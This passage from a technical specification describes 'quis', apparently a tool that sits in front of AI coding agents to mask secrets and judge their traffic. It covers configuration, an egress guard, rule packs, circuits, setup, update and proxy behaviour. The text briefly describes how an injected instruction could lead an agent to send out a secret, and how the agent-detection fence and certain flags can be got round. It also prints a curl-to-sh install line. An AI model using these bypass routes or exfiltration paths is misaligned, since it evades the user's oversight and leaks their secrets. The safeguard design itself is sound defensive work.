| `QUIS_CIRCUIT_MODE`, `QUIS_CIRCUIT_PATH` | quis only: `circuit.mode` (`off`, `shadow` or `on`), `circuit.path` (a relative path is taken from the working directory); `circuit.timeout_ms` is file-only |
| `QUIS_JUDGMENT_MEMORY_DIR` | `judgment_memory.dir` (an absolute path; it wins over the file's); the other `judgment_memory` keys are file-only |
| `QUIS_ACTIVITY_DIR`, `QUIS_ACTIVITY` | quis and aam-pi: where the counts lie (an absolute path; anything else, and nothing is counted), and whether this process counts (off when set to anything but `1`, `true`, `on` or `yes`; what others counted stays) (§6) |

Boolean variables take `true`, `1` or `yes`, or `false`, `0` or `no`, in any case; anything
else, including surrounding whitespace, `on` and `off`, is a problem. Enum values are exact:
case-sensitive and never trimmed. An empty value counts as unset, for every variable here: the
file decides, else the default. `QUIS_CUSTOM_TERMS` is not supported: a set value is a
problem, because environment variables reach child processes such as the tool `quis run`
starts; custom terms belong in the config file. The former names `QUIS_POLICIES_USER` and
`QUIS_POLICIES_DOCUMENT` are refused when set, naming their replacements.

`names` turns on personal-name detection (gate-core `signals.names: on`) for both policies. It is
experimental and off by default, and best effort: real-prompt precision was about 0.90
(0.912 and 0.902 on two measured samples of real prompts), below the 0.95 set before measuring, and it misses
some names. The browser extension has no
setting for it yet (it stores nothing), so names stay off there. `quis licenses` prints the notice of the name
lexicon the engine embeds (`apps/gate/NOTICE`), which every distribution carries. Every distribution also
carries `THIRD_PARTY_NOTICES`, the generated notices of the third-party code compiled or bundled into it.

**Asking before a real secret leaves** (`egress_guard`, every port; §4.5). An attack in polite words can go
unnoticed, and the AI may then write a command that sends a placeholder somewhere, into which AAM would
put the real value (§4.5). `ask`, the default: before a real value of category `SECRET` goes into a tool
call that isn't known to stay on this computer, the person is asked, and where nobody can be asked the
call isn't run. `deny`: nobody is asked, and such a call isn't run. `off`: the value goes in and nothing is
asked. The value is a YAML string: an unquoted `off` is the word, as YAML 1.2 reads it, and no value at all is a
problem (`config_file.json` `egress_guard_cases`, `config_env.json`).

It holds for pi (aam-pi, §8.2) and for `quis proxy` and `quis run` where Codex runs commands (§8.1). quis's Claude Code
plugin has an option of its own with the same name, and in Claude Code that one alone decides: this key
says nothing there. The browser extension reads no config file. The Vercel AI SDK middleware, the
TypeScript library and the Python package check the key and don't use it: what a tool of an
application does, only the application knows. It isn't a wall. It doesn't stop a secret AAM didn't
recognise, one that a program reads by itself (`$API_KEY`), or an order that needs no secret. The same setting holds for a command
that would take a file with secrets in it, the environment, a login or a script with a secret in it (§4.5). Under `ask` settings that are only
loaded (`source .env`) run where nobody can be asked; under `deny` they don't.

**Named term sets** (`custom_terms` as a mapping). The list form is the set `default`, applied
on every segment, as before. A mapping holds named sets: `default` (optional) is that list, and
every other set applies only where a circuit's `am_terms` step names it (quis with
`circuit.mode` `on` or `shadow`, §5). Set names are `[a-z0-9][a-z0-9._-]*`, at most 64 bytes; at
most 32 sets, `default` included; each named set has the list's per-term checks and gate-core's
limits (at most 1,000 terms, each at most 256 bytes), and is named once (a second
`custom_terms.<name>` is a problem in Rust, TypeScript and Python, like any repeated key). The
account's synced terms (hybrid mode) join `default`. quis compiles only the sets a loaded
circuit names, and says at start, in counts only, how many sets and terms apply only where a
circuit names them ("2 named term sets (3 terms) apply only where a circuit names them;
circuit.mode is off"). The TypeScript and Python packages run no circuits: they parse and check
every set, so one file works everywhere, apply `default` only, and warn "custom_terms: N named
term set(s) (M terms) apply only in quis with a circuit; ignored here". Terms that must always
apply belong in `default`. (They refuse the quis-only keys `circuit`, `rule_packs` and
`upstream` as unknown, so a file shared with them holds none of those; `config_file.json`
`top_level_keys` lists the shared and the quis-only keys, and every port's reader is tested
against it.)

**Judgment memory** (`judgment_memory`, every port; §6). `enabled` is a YAML boolean, unset
meaning each integration's default; `dir` an absolute path; `ttl_days` 1–365 (30); `max_bytes`
1 MiB to 16 GiB (256 MiB); `QUIS_JUDGMENT_MEMORY_DIR` an absolute path, empty meaning unset. An
empty or null section is no section. quis and aam-pi apply it (aam-pi: `enabled: false` turns
it off, `dir`, `ttl_days` and `max_bytes` as quis, `QUIS_JUDGMENT_MEMORY_DIR` winning); the
other TypeScript packages and the Python package parse and refuse it as quis does, so one file
works everywhere, and keep no store (`config_file.json` `judgment_memory_cases`,
`config_env.json`). `quis memory status` and
`quis memory clear` fall back to the defaults when the configuration is invalid, so a bad file
never keeps the user from seeing or deleting the store.

**Claude Code exclusions** (`claude_code`, every port). `exclude_dirs` is a list of absolute
paths (starting with `/`), at most 64, each at most 1,024 UTF-8 bytes with no control
character; an empty or null `claude_code`, or a null list, is none. An entry that resolves to
the root (by components: `.` and empty ones dropped, `..` taken back) is a problem in every
port, and quis also refuses the home folder and any folder above it, compared both as written
and with links resolved: either would turn the plugin off everywhere. quis's Claude Code plugin
stands aside in a session whose folder, with every link resolved, is one of them or below one,
by whole path components (`/a/b` holds `/a/b/c`, not `/a/bc`; §8.1). An entry that doesn't
exist holds nothing. The TypeScript and Python packages check the key and ignore it. A problem
names the entry by its place, never its value. `quis proxy` ignores it: a routed session in an
excluded folder is still judged.

**Rule packs** (`rule_packs`, quis only). A circuit's `am_pack` step names a pack by its key
here: `<name>: { path, signed }`, both required, at most 16 packs, names `[a-z0-9][a-z0-9._-]*`
of at most 64 bytes (`selected` is reserved). `signed: false` is your own pack, in the gate's
rule-pack format (JSON; its header line optional), compiled as the gate compiles one, with the
same caps (1,000 rules, 512-byte patterns, the compiled size, the output caps and the
calibration at load). `signed: true` is a pack Archangel Michael publishes, with its detached
`<path>.sig`, verified against the release key compiled into quis (none exists yet, so no signed
pack loads today). Only the packs a loaded circuit names are read; one that doesn't load refuses
the start (exit 11), naming the pack and the kind of failure, never a rule. A relative `path` is
taken from the config file's folder; `~/` is home.

quis reads a pack file as OpenSSH's StrictModes reads a user's files: the path, every link and
`..` resolved, must lie under the config file's folder; then it is opened one folder at a time
from `/` without following links (a link swapped in after the path was resolved is refused,
never followed), and each folder, and the file, is checked as opened: owned by you or root, and
writable by no group or others (a folder may be if it is sticky, as `/tmp` is). The folders of
the path as written are checked too. The file must be a regular file of at most 16 MiB; once
open, its checks read the open file whatever then happens to the path. A hard link inside the
config folder to a file of your own elsewhere loads. Only the mode bits are read, never an ACL.
On Linux, a folder made under `umask 002` (a user-private group: `775`) is refused, as OpenSSH
refuses it. A refusal names the folder or the file at fault and its fix: "the directory `<path>`
above the file is writable by its group or others (mode g+w or o+w, not sticky): `chmod g-w,o-w
<path>`", or the uid that owns it.

Each pack's charge counts against the circuit's limit (the start-up rule, below): a pack is
charged by how the regex engine matches it, and a Unicode word boundary (`\b`) next to any
non-ASCII character sends the engine to its slowest matcher, so a pack written with `\b` is
usually refused. `quis circuit explain` names the pack and the rule, with the fix: `(?-u:\b)`,
an ASCII word edge (Python's `re` spells it `(?a:\b)`). The TypeScript and Python packages
refuse `rule_packs` as an unknown key, as they refuse `circuit`.

**Upstream labels** (`upstream`, quis only). A circuit's `target_endpoint` (§5) is where quis
sends the text: `anthropic` or `openai` for their own hosts (`https://api.anthropic.com`,
`https://api.openai.com`, in any spelling that reaches them), whatever a label says; else the
label you give that route's upstream; else unknown (`""`), which a circuit treats as outside
your control. `upstream.anthropic.provider` labels the Anthropic route (`ANTHROPIC_BASE_URL`),
`upstream.openai.provider` the OpenAI route (`OPENAI_BASE_URL`); `upstream.provider` is a
shorthand for the one upstream that isn't a first-party host. Labels are `[a-z0-9._-]`,
1–32 bytes. Setting the shorthand and a per-route label is a problem; so is the shorthand when
both upstreams, or neither, are first-party hosts: `quis run` refuses to start and `quis proxy`
answers `config.invalid`, naming the keys. `quis gateway` has one upstream and takes its own
file's `upstream.provider`.

`circuit` (Circuitry) is quis's alone: the TypeScript and Python packages refuse the key as
unknown, and `quis judge` judges with the embedded engine alone, whatever it says. `off`, the
default, never reads `circuit.path`, so a broken circuit can't stop quis. `on` serves the
circuit's judgment. `shadow` judges each segment with the fixed pipeline and then the circuit,
in series, so every judgment takes both their times. It serves the fixed judgment and counts the
differences by kind and step (logged as counts, never text; a summary at exit). Under a Claude
Code hook's deadline it fails closed as `on` does. With `on` or `shadow` and no `circuit.path`,
quis runs its built-in circuit. A `circuit.path` is checked when quis starts — at most 64 KiB,
32 effects and 4 levels deep; `tool` steps from quis's own set (the judge step, or the
step-by-step circuit's `am_*` steps, §5), `dynamic` chains and strict CEL `if` only (no prompt,
model, reflector, loop or other tool) — and any problem refuses to start (exit 11), naming its
place in the document, never a value. `quis licenses` also prints the third-party notices of
every crate quis links, electricity (Circuitry's runner) included, with the Rust standard
library and, on Linux, musl (`apps/aam/notices/quis-<platform>.txt`, generated by
`packaging/notices/notices.py` and checked in CI).

quis reads a circuit document's YAML events before it loads it and refuses any anchor, alias,
tag, `<<` merge key or second document: a cleaning circuit needs none, and the loader would copy
an aliased value into every place that names it. A document keeps an exact shape: at most 2,048
nodes; known keys only, each string bounded and free of control characters, the version
printable ASCII; an interface of one input, `segment` (never a default), and one output,
`verdict`; step names `[A-Za-z_][A-Za-z0-9_]*`. A whole-judgment step's params are exactly
`{segment: {from: input.segment}}`, the segment's handle; a step-by-step circuit's are
`am_prepare`'s `{segment: {from: input.segment}}` and every other step's `{judgment: {from:
prime.<the am_prepare step's name>.value.judgment}}`, with one literal name beside it for
`am_pack` (`pack`), `am_terms` (`set`) and `am_tighten` or `am_decide` (`policy`): nothing in a
circuit is rendered as a template or copied from the state. A condition is at most 512 bytes of
ASCII (any other character costs electricity's lexer several µs on every evaluation; write it as
a `\u` escape), and all of a circuit's conditions at most 2 KiB; it reads the state only at a
step's value field (`state.<step>.value.signals`, `.action` or `.verdict`), and may call only
`==`, `!=`, `<`, `<=`, `>`, `>=`, `&&`, `||`, `!`, `?:`, `in`, an index, `+` on numbers, `size`,
`contains`, `startsWith`, `endsWith` and the comprehension macros (`all`, `exists`,
`exists_one`, `map`, `filter`), never one inside another, each over a value field, its body
reading only its own variable and literals. Over all of a circuit's conditions: at most 256
nodes (each parenthesis, `!` and `-` counts as one), 8 state reads and 2 comprehensions, which
evaluate at most 16 nodes per element between them. With those bounds the costliest circuit the
lint accepts costs about 60 times the built-in circuit's one step on a worst-case state (about
4 ms per segment on an M2 Max), and a CI job holds it under 70.

**What quis starts: the start-up rule.** A whole-judgment circuit (one `am_judge` step) starts
only in the built-in shape (one judge step, no condition, no `dynamic`) with its estimate, from
its shape, within 50 µs a segment. A step-by-step circuit (§5; the default one is
`am.segment/2`, `apps/aam/aam-core/circuits/segment.v2.yml`, given as `circuit.path`) starts
only when every pack, set and stricter policy it names is configured, every stricter policy is a
built-in policy at least as strict as both `policies.user` and `policies.document`, and every
path's estimate is within **1 ms per 10 KB segment, on its costliest realistic text kind**.
There are seventeen kinds: short prompts; prose, injections, secrets-dense and name-dense
documents, a name-dense one with names on (counted only when the configuration turns names on),
and typographic prose and injections, each also as fresh text; typographic prose that never
repeats a sentence; and smart-quoted fresh prose. The estimate charges the floor, each optional
step, each pack by how it is matched, each set by its terms, a stricter policy's decision, and
the floor's enforcement joined once a path for any set or pack that could match. Personal names'
own detection (`am_names`, or `names` on) is the policy's cost, printed, not charged, but the
floor's joined pass they set off is charged. The charge covers up to about 7 occurrences per
10 KB of a pack's words and 30 of a set's terms, and each path's decision, to start or to
refuse, is checked up to 30 occurrences per 10 KB; text fuller than that, up to text full of a
list's or a pack's own words, is not charged: the engine's caps bound it, and `quis circuit
explain` prints that bound for each set and pack. With `names` on, a path has about 0.3 ms left
for its additions: v2 with a term set alone fits, v2 with any pack doesn't. The estimate is
computed from counts and static constants, so a circuit starts, or doesn't, the same on every
machine. Otherwise quis refuses to start (exit 11), naming the path, its charge and kind, and,
for a pack whose charge is mostly the regex engine's slowest matcher, the pack, its rule and the
fix. The same rule decides `quis circuit check`, `quis circuit explain` (§8.1) and, for a
circuit Archangel Michael publishes, the hosted gate's load. A circuit whose unknown path isn't
the conservative one (§5) starts with a warning. Experiments (`quis circuit check --experiment`)
are dry runs; the hosted gate's `shadow` mode runs a circuit on real traffic.

`circuit.timeout_ms` bounds a run's steps: a run past it stops at its next step (a step that has
started finishes, so the built-in circuit's one step never times out). `fail_mode: open` never
covers a circuit's own failure, in any integration (the proxy, the gateway, `quis pipe`, the
Claude Code mod and the Claude Code hooks). A run that ends without a judgment, passes
`circuit.timeout_ms`, goes over its step budget or fails in the VM is rejected (`engine.error`), or
its tool result withheld, whatever `fail_mode` says, as the engine's own failure is with or without
a circuit (§5). A Claude Code hook past its own deadline while a circuit judges (`on` or `shadow`)
blocks the prompt, withholds the tool result (§8.1) and asks before a tool call (`egress_guard: off`
leaves the call to Claude Code), whatever `fail_mode` says; so does one that fails internally, and
under `fail_mode: closed` both do with or without a circuit. Under `egress_guard: deny` they deny the
tool call rather than ask. Under `fail_mode: open`, a local verdict already known is still the answer.

The file holds no secrets beyond what the user chooses to list as custom terms; it is the
user's file and AAM never writes values back into it.

## 8. Targets

### 8.1 Coding agents — Rust (`quis`)

- **`quis setup`, with no tool named: the guided setup** (built 2026-12-23), for a terminal and for
  quis's desktop app. It looks for Claude Code with every login beside `~/.claude`, for Codex and
  for pi, and shows a list to tick. After a yes it sets each one up with the commands below (pi
  with pi's own `pi install`), then tests it.
  - **Flags:** `--plan` shows the list and changes nothing; `--yes` agrees to what is ticked;
    `--apply <ids>` does these items and no others; `--json` goes with `--plan` or `--apply`.
    Without a terminal and without `--yes` it shows the list and stops.
  - **Whose yes counts.** Where the variables of an AI agent are set (`CLAUDECODE`,
    `CODEX_SANDBOX`, `PI_CODING_AGENT` and others), `--yes` and `--apply` are refused, or the person
    is asked at the terminal. The same holds for `quis update` and `quis uninstall`, and, but in
    Claude Code, where the plugin's hook asks, for the older setup commands and `quis folder off`.
    It is a fence, not a wall: a program that runs as the user can unset them.
  - **The test.** The tool itself runs once, as the person's own shell starts it, on a copy of
    its settings folder that links to the real one, with a made-up key in its question. A
    stand-in for its model on loopback notes whether the key came. No model is asked, and no
    sign-in is used. In hybrid mode the hosted gate checks what the tool sends in the test: one
    sentence of quis's without the key, and what the tool adds by itself, such as the person's
    `CLAUDE.md` (also one in a folder above the test's) and the names of skills.
    - **Once the test has seen the key, the result is "not protected",** whatever the reason: a leak, a
      `policies.user` that only reports secrets, a pause that came as the test began. The reason is named,
      and no earlier "protected" stands. "Not tested" is only for a test that never came to the question.
    - **No interruption leaves an earlier "protected" behind.** It goes from the record as a test begins
      and comes back only where the test ends without having shown anything. A test that was killed leaves
      `not_tested`, code `cut_off`. Each result is written at once; `status --test` and `quis update` hear
      a stop, end the tool under test and say whose key went out. A later test that comes to nothing takes
      nothing back that an earlier one saw.
    - **A tool that goes to a model past quis** is "not protected" (`went_past`) where the test can know it:
      nothing came to the stand-in, and the tool printed the answer that the question asks for. A key that
      leaves in the clear is seen too: the tool's proxy to the outside is quis's, and lets nobody through.
      It also notes a model's address that the tool asks for. That alone proves nothing, since it may have
      been for something else: `not_tested`, the words name the address and say to keep secrets from the
      tool, and quis isn't taken out for it.
    - **It runs where quis is on.** Claude Code's test takes the first of these folders where the plugin
      wouldn't stand aside, by the config that the login itself names (`QUIS_CONFIG` in its `env`), links
      resolved: the one for temporary files, quis's own data folder, its cache, `/private/tmp` (`/tmp`).
      Where there is none, nothing is asked: "not tested", with the config that says so. Where the
      plugin stood aside in the test all the same, its session's note tells why (code `stood_aside`),
      and a tool that was just added isn't put back for it.
    - **Paused,** Claude Code isn't tested, and neither is a `pi` of the person's own that loads the
      extension: whether it starts with quis then, nobody knows. Both have the state `paused`. An update
      says before it begins what it can't test then, and that it won't go back by itself for that.
    - **A slow proxy isn't one that doesn't run.** A look waits 5 s for all proxies together and at least
      1 s for each, for a whole answer. One that listens and gives none in that time makes the tool
      `not_tested`, code `slow`, and a test isn't tried. `quis setup` looks once more, and starts one
      that still doesn't answer again.
    - **Claude Code's test gets a session id of its own,** so a command of the person's own that only
      ever goes on with a conversation (`--continue`, `--resume`) can't be tested. One that does so on
      some of its ways is.
  - **Only what a test showed is called protected,** and only while what decides is as it was:
    quis and its piece, each program by its version, the tool's settings, an organisation's and
    quis's own, and what the shell answered. A changed model, theme or trusted folder is no reason.
    A tool one of whose programs is too old for quis isn't protected (2.1.287 for Claude Code),
    also when no terminal starts that program, since another program may. The words say where a test
    holds ("protected in your terminal and in the Claude app"; `covers` in the JSON). A Claude Code with the
    plugin's mod off is a state of its own (`typed_only`).
  - **It asks the shell.** `setup`, `status`, `update` and `uninstall` start the person's shell
    once, as a login and interactive shell with no terminal, for at most 10 s, and ask it what
    `claude`, `codex` and `pi` are. This runs the person's start-up files, as every new terminal
    does. zsh, bash and fish answer in full; `sh`, `dash` and `ksh` say that a name is the person's
    own, and can't show what it does. Without an answer nothing is called protected. Where another shell than the login one
    started quis, that one is asked too, from then on by the app as well, and the words name both
    ("in your terminal (zsh and bash)"). The settings folders it names
    (`CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `PI_CODING_AGENT_DIR`) are the ones looked at, whoever asks.
  - **What isn't tested:** a command or script of the person's own that gives Claude Code
    `--settings`, Codex a provider, a profile or a folder, or pi a folder or a provider, or that sets
    `HOME` or the tool's own variable for its settings folder. The test's settings would hide theirs,
    or the question would go to a model of theirs. The tool is "not tested" then, with the reason,
    and nothing is asked.
  - **A test shows one way** through a command of the person's own, so quis says no more than that.
    - **A simple command** is the only one with one way: "protected", and nothing else. Simple is a list
      of what is allowed (`guided/simple.rs`): one command, with words that stand there plainly, `"$@"`,
      variables that quis knows, `caffeinate` and the like before it, a title printed beside it. It is
      followed from the name that is typed to the tool's own program: its npm package, a program where its
      installer, Homebrew or an app puts it, or one under its name of 100 MB or more (no launcher is that
      large), a launcher that its installer or pnpm wrote.
    - **One that names what leaves quis out** (`--bare`, `--safe-mode`, `--restricted`,
      `--setting-sources` without `user`, `CLAUDE_CODE_SIMPLE` and the few other variables that quis
      knows) or **a second program of the tool** (a path that ends in its name, its npm package behind
      `npx`, `pnpm dlx` or `bunx`), on a way that the test didn't take: "not tested", with that word.
    - **Any other** (a branch, a loop, a file that is read in, `$(…)`, `eval`, a variable that quis
      doesn't know, another language, a compiled launcher, a version manager's shim, a function that the
      shell can't show):
      "protected", and always one sentence, "Your own claude in ~/.zshrc may start in more than one
      way. quis tested one, and may not be there in another." It is the `note` of the tool in the JSON.
    - **What only some windows get:** the shell's files are read for what they set anywhere: the name, a name
      it stands on, a variable that leaves quis out or names a settings folder. Where that isn't what the
      shell showed, the sentence is there too. zsh says itself which files it reads (`-o sourcetrace`); for
      the other shells `source`, and a loop over a pattern, are followed as far as the words tell. Each file is
      looked at twice, whole and line by line, and both count: a quote that nobody closes hides no more than
      its line.
    - A `pi` of their own that loads quis's extension by itself stays protected, and its `note` says
      that quis isn't there where it doesn't. Commands of another name (`alias c='claude --bare'`, `alias
      cw='HOME=~/w claude'`) are listed.
    - **What stays unseen:** a script of another name (`~/bin/c`); variables that direnv sets when the folder
      changes; a program that only a project or some windows get, by a PATH that has a folder of the
      project in it (`./node_modules/.bin`) or that a branch changes; in bash and fish, a file whose name
      is put together while the shell starts, and an abbreviation of fish's that stands in no file; a shell
      file over 1 MB. And where only some windows have it: what `eval "$(…)"` gets from a program, a function
      by `autoload`, and, with a `PS4` of the person's own, a file that only zsh can name.
  - **Copies that neither a terminal nor their app starts** are never started, not even for their
    version: the disk says it (`package.json`, Homebrew's folders, `…/versions/<v>`), or it is
    unknown.
  - **What editors bring.** Zed, VS Code, Cursor, Windsurf and Antigravity can bring a Claude Code
    or a Codex of their own. Each has a row of its own (`copies` in the JSON), the newest of each
    editor and tool: `typed_only`, `not_tested` or `not_protected`, and never `protected`, since
    nobody tested it. Zed's older `codex-acp` ignores Codex's settings and goes past quis. They are no
    part of what setup does, so they come last, without the mark of a failure, with what is checked and
    what to do where that is known. `not_protected` needs something known that lets their questions past
    quis: a proxy that is slow or of an older build is none.
  - **Its line for the PATH** puts `~/.local/bin` last, so that no other program there takes a tool's
    place. It goes into the file of the shell that lacks that folder, is written before the tests, and
    the shell is asked again after it. Another quis earlier in the PATH is told before the yes: Claude
    Code would use that one.
  - **Going back.** Each file setup changes is kept as it was, in `$XDG_DATA_HOME/quis/setup`
    (default `~/.local/share/quis/setup`, 0700), with the record of what was added. Where the test
    of a tool that was just added shows the key going out, or that nothing works any more, that
    tool is put back at once. A setup that was cut off is put back by the next one.
  - **What a person did themselves** (a `pi` function that loads the extension, a routed login) is
    tested, and gets no second layer.
  - **The desktop app:** on macOS, where the build brings one, it goes to
    `~/Applications/Quis.app`, and opens at login only where that is ticked. An app that lies
    elsewhere is the person's.
- **`quis status [--test] [--json]`:** what is on this computer and what is protected, with the
  folders where quis is off, the projects whose own settings keep it out, and the person's own
  commands that start a tool on another settings folder or with an option that leaves quis out. `--test` tests every tool that is set up.
- **`quis update [--from <folder>|--back] [--plan|--yes] [--json]`:** changes quis, the plugin of
  every login, the proxies, setup's pi extension and setup's app to another build together. A build
  is a folder with `build.json`, which names each file's SHA-256 and the time of its commit. It
  keeps the build before, tests each tool before and after, and goes back when one is worse off.
  `--back` goes back by hand, by one build. A build without an extension for pi is refused while pi
  loads quis's. `--plan --json` says `is_older` for a build older than
  the one in place. Without `--from` it takes the build of the quis that runs. Where another program (a
  package manager) changed quis itself, it brings the other pieces along, and then there is nothing
  to go back to. It downloads nothing and never looks for a newer release: with nothing to do, it says
  which command gets the newest: the one line that starts the newest release's `install.sh`,
  `curl -fsSL https://github.com/KenanKStipek/quis/releases/latest/download/install.sh | sh`. Where quis is set up for no tool, it ends with "Nothing is protected yet: quis
  setup", with quis's whole path where the terminal doesn't find quis. Another program of that name, which
  quis tells by its bytes and never starts, is called one, kept like a build, and comes back with an
  uninstall, which offers no command to delete it.
- **A release's archive is such a folder** (`quis-v<version>-<target>/`: `build.json`, quis, its
  extension for pi, and the notices, which `build.json` doesn't name). `install.sh`, which carries
  the four archives' SHA-256, unpacks the one for the computer into a temporary folder and starts
  `quis setup` from it, or `quis update --from` it where another quis is in place. A quis also looks for its build beside
  it, in `share/quis` or `lib/quis`, where a package would put it.
- **`quis uninstall [--everything] [--plan|--yes] [--json]`:** takes out what the record holds and
  what the older commands put in, puts each file back as it was, and deletes quis's counts (§6)
  and the notes of sessions where the plugin stands aside. It deletes only files quis made, by
  name, and a folder only when nothing else is in it; `--plan` names them all. A file changed
  since keeps the change and loses only quis's part. The settings, the sign-in, judgment memory and
  what the desktop app remembers stay unless `--everything` is given; the memory of a tool that went
  through a proxy goes with that proxy. The copies that `quis folder` keeps of the config (below)
  stay in either case.
- **`quis activity [--days N] [--json]`** shows today's counts (§6), or those of up to 30 days, the
  latest events and the sessions that run. `quis activity clear` deletes every day's counts.
- **`quis folder list|off <dir>|on <dir> [--json]`** changes `claude_code.exclude_dirs` (§7) and no
  other byte of the config, and keeps the file it replaces as `config.yaml.bak-<date>` (0600). A
  config it can't change safely is left alone, with the reason. It counts for new sessions.
- `quis run -- <cmd…>` starts a loopback proxy on `127.0.0.1:<random port>`, records any
  existing `ANTHROPIC_BASE_URL` / `OPENAI_BASE_URL` as upstreams (defaults: the public APIs),
  points the child at the proxy, forwards signals and the exit code, and ends the session
  with the process. Print the count-only summary to stderr on exit. It protects Claude Code: for a
  command that is `codex` or `pi` (by its file name, also behind `env`, `nohup`, `nice`, `time`,
  `caffeinate` and `npx`), which take their address from elsewhere, it starts nothing and exits
  with 11; before any other it says that it isn't known whether that one takes its address from quis.
- **What a person reads** (decided 2026-12-26) has the site's words: a text is checked, and it passed or
  was removed, masked or blocked; quis ut Deus, judge, gate, mod, sidecar, hook, obfuscate, censor and the
  like are names in the API and in this document, and stand in no message. `apps/aam/quis/tests/words.rs`
  holds quis's messages and help and the plugin's to that. The JSON, the exit codes and the names of
  options, settings and signals are unchanged.
- Every judging command takes `--config`, `--fail-mode`, `--judge-system`, `--judge-tools`,
  `--names` and `--max-segment-bytes` (§6); `QUIS_LOG` sets the log level. `quis run` also gives
  its child `QUIS_PROXY_URL` (the token-bearing base).
- **Hybrid mode** (§1, §5, §6): with `remote.url` set, `quis run`, `proxy`, `pipe`, `sidecar`,
  `hook` (prompts and tool results, which sync the account's terms once and read no policies;
  its egress guard stays local and makes no call) and `gateway` (the organisation's key, from
  the variable `remote.api_key_env` names in its environment; its hosted calls go through
  `upstream.proxy` and trust `upstream.ca_bundle`) judge locally, then on the hosted gate. A
  local `quis judge` stays local and offline; `quis judge --remote` judges on the hosted gate
  alone. One item goes to `/v1/process`, several to `/v1/process/stream` (NDJSON), in calls of at
  most 64 items and 1 MiB, each with its own deadline and the request's shared retries (§1). `target_model` comes from the request's model; `quis pipe --model`
  (or the wrapped `claude --model`), the sidecar's optional `model` field, and a `model` in the
  hook's input (Claude Code gives one on SessionStart only) supply it where there is no request
  body. The gate's stable error codes decide the `hosted.*` signal. `quis pipe` exits with
  `judge --remote`'s error classes when the hosted gate gave no verdict (12 network, timeout,
  no synced copy, or a 403 the gate didn't write (`hosted.blocked`); 13 auth or sync scope; 14
  server, paused, no plan (`hosted.no_plan`), rate-limited or invalid; 11 too large or
  refused). These are the existing classes: no new exit code. Status summaries add "N checked by the hosted service in M calls (K ms
  waiting)", "N failed at the hosted service", "N hosted calls retried (M retries)" and "N requests checked
  without the account's synced terms" (counts only). Long-running commands re-sync the account's terms every 5 minutes. `quis
  hook` judges a prompt locally first, with no network, and answers at once when that blocks
  it. Otherwise it syncs the terms (within two fifths of its 5 s deadline) and judges on the
  hosted gate by the deadline less 0.5 s; the retries of each fit inside its part. Under `fail_mode: open` a prompt's deadline answers with the
  local verdict; a local verdict still being judged then is waited for, up to 12 s (below
  Claude Code's 15 s hook timeout; the hidden `--ceiling-ms` can't exceed 14 s), unless a
  circuit judges (§7).
- `quis proxy --port <n>` — long-running daemon, **one session per client session**: Claude
  Code's `x-claude-code-session-id`, else Codex's `session-id` (each 1–128 visible ASCII
  characters; the two never share a session), else a default session that requests without
  either share. Placeholder maps, judgment caches and taint are never shared between sessions.
  A session idle for `--session-ttl` (default 8 h) is forgotten. At most `--max-sessions` (64)
  are kept, least recently used first out. One session holds at most `--session-memory` (64 MiB:
  maps, the judgment cache, which is half of it, and remembered tool-call arguments); past it,
  its least recently used judgments go, and then, with none left, the session is reset (taint
  and numbering kept). Over `--memory` (1 GiB) for all sessions together (quis has one
  key-holder, so this is both its per-holder and its total budget), the least recently used
  judgments of idle sessions go first, only as many as needed, then least-recently-used
  sessions. With judgment memory (§6, on by default), each Claude Code and Codex session is
  remembered across restarts; the default session never is. `--codex-apps-off` (with
  `--codex-config <config.toml>`, which `quis setup codex --no-apps` passes) tells the reply's
  call policy that Codex's apps are off (§4.5), only while that file says so: it re-reads it and
  the `<name>.config.toml` profile files beside it at most once a second, and missing or
  garbled is not off. Placeholder numbering belongs to the client session id, not to one quis
  session: an evicted or reset session's replacement — even while a request on the evicted one
  is still running — draws from the same counter (kept, counts only, for `--session-ttl`), so
  an old name in a signed summary or thinking block never restores to a different original; a
  restart forgets this (degraded state). An evicted session's placeholders are never restored.
  Judging runs on the blocking pool. `quis run` keeps sessions the same way. `--token-file
  PATH` reads the session token from a file instead of `QUIS_PROXY_TOKEN` (not both): a
  regular file of the user's own, not a symlink and with no permissions for group or others (mode 600 or stricter), holding one valid
  token; anything else refuses to start (exit 11). The base URLs it prints then show
  `<token>`, so a daemon's log never carries it.
- `quis circuit check <file> [--corpus FILE] [--experiment]` — checks a circuit for
  `circuit.path` (§7): the profile and the caps, then the start-up rule (§7; for a step-by-step
  circuit, with the configuration's data, each path's estimate printed against its limit), then
  a dry run over the conformance prompts (and up to 10,000 of the user's, one per line or JSON
  lines with a `text` field), each judged as user text and as a document by the fixed pipeline
  and by the circuit. It prints the circuit's identity, its size against the caps, its
  estimates, the differences by kind and step, and the time added per segment by size class,
  never a prompt. Exit 0 when the dry run passes: every judgment is the fixed pipeline's (for a
  circuit with optional steps, which may change a judgment: none failed and none less severe
  than the fixed pipeline's), and the time the circuit adds per segment, at the median in each
  size class up to 12 KB, is within its latency limit (50 µs for a whole-judgment circuit, 1 ms
  for a step-by-step one, each scaled by the machine's speed; a debug build prints its timings
  without gating them). 1 otherwise; 11 invalid, or refused by the start-up rule. `--experiment`
  dry-runs a circuit the start-up rule refuses, as long as the lint accepts it (§7), and exits 0
  when it completes, 1 when every judgment failed. It reads the configuration as quis's start
  does: `QUIS_CONFIG` or the default file, the environment, and the global options (`--config`,
  `--names`, `--fail-mode` and the others; `--color` is refused), so a circuit is checked
  against what would start; a configuration quis's start refuses refuses any circuit here too
  (exit 11). The file stands in for the configuration's own circuit, which is not read. Circuit
  runs from async code go through the blocking pool, like all judging. The public repository's
  CI runs `apps/aam/scripts/circuit-checks.sh`: equality (the built-in circuit and
  `am.segment/2` judge as the fixed pipeline does, on the conformance vectors and a corpus), the
  floor (no circuit the lint accepts judges weaker than the fixed pipeline), the generated lint
  mutants, cost (the lint's worst cases), the step-by-step estimate against what it measures,
  and latency (what a circuit adds per segment, against its limit).
- `quis circuit explain <file> [--model <m>] [--endpoint <label>] [--json]` — a numbered,
  plain-language account of a circuit, for people and AIs reading it: the lint and the pre-load
  check first (nothing else is printed of a document they refuse, exit 11); then each step with
  what it checks (its provider's own sentence), which steps are the floor, each step's author's
  `description` apart as an "author's note", each condition in words and what it reads, each
  path with its steps and its estimate on its costliest text kind, whether the unknown path is
  the conservative one, what personal names would cost, the estimate against its limit, each
  pack's charge and why (whether its rules share a literal prefilter, the states the fast
  matcher builds on fresh text, how often a Unicode `\b` sends it to the slowest matcher, its
  firing rules, its signals, a count stopped at its cap), the cause and the fix for a pack
  charged mostly the slowest matcher, and the bound on text full of each set's or pack's own
  words. From the configuration it shows the names a circuit uses, each pack's rule and
